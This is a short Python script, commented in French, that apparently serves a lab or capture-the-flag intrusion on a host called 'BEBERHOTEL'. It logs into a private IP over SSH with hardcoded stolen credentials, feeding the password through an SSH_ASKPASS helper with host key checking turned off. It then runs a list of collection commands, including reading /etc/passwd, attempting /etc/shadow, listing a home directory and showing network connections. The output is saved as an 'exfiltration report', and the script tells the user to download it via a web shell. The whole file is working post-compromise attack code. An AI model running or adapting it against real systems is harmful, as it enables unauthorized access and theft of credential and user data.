import os
import subprocess
import datetime

# --- CONFIGURATION DES IDENTIFIANTS COMPROMIS ---
TARGET_USER = "osiris"
TARGET_HOST = "192.168.20.20"
TARGET_PASS = "Osiris"
ASKPASS_PATH = "./askpass.sh"

def run_remote(command):
    """Exécute une commande SSH de manière automatisée"""
    # Création de l'injecteur de mot de passe (méthode offline)
    with open(ASKPASS_PATH, 'w') as f:
        f.write(f"#!/bin/sh\necho '{TARGET_PASS}'")
    os.chmod(ASKPASS_PATH, 0o700)

    env = os.environ.copy()
    env["SSH_ASKPASS"] = ASKPASS_PATH
    env["DISPLAY"] = ":0"
    env["SSH_ASKPASS_REQUIRE"] = "force"

    ssh_cmd = [
        "ssh", "-o", "StrictHostKeyChecking=no", 
        f"{TARGET_USER}@{TARGET_HOST}", command
    ]

    try:
        res = subprocess.run(ssh_cmd, env=env, capture_output=True, text=True, stdin=subprocess.DEVNULL)
        return res.stdout if res.returncode == 0 else f"ERREUR: {res.stderr}"
    finally:
        if os.path.exists(ASKPASS_PATH):
            os.remove(ASKPASS_PATH)

def main():
    print(f"[*] Démarrage de l'exfiltration sur {TARGET_HOST}...")
    timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    report_file = f"exfiltration_report_{timestamp}.txt"
    
    # Liste des "Objectifs" de l'audit
    objectives = {
        "Informations Système": "uname -a; uptime",
        "Utilisateurs": "cat /etc/passwd | cut -d: -f1",
        "Connexions Réseau": "netstat -antp | grep ESTABLISHED",
        "Fichiers Sensibles (Home)": "ls -R /home/osiris",
        "Tentative de lecture Shadow (Test de Privilèges)": "cat /etc/shadow 2>&1"
    }

    with open(report_file, "w") as f:
        f.write(f"=== RAPPORT D'EXFILTRATION BEBERHOTEL - {timestamp} ===\n\n")
        
        for title, cmd in objectives.items():
            print(f"[*] Collecte : {title}...")
            result = run_remote(cmd)
            f.write(f"--- {title} ---\n{result}\n\n")

    print(f"\n[+] Terminé ! Toutes les données ont été sauvegardées dans : {report_file}")
    print("[*] Vous pouvez maintenant télécharger ce fichier via votre Web Shell.")

if __name__ == "__main__":
    main()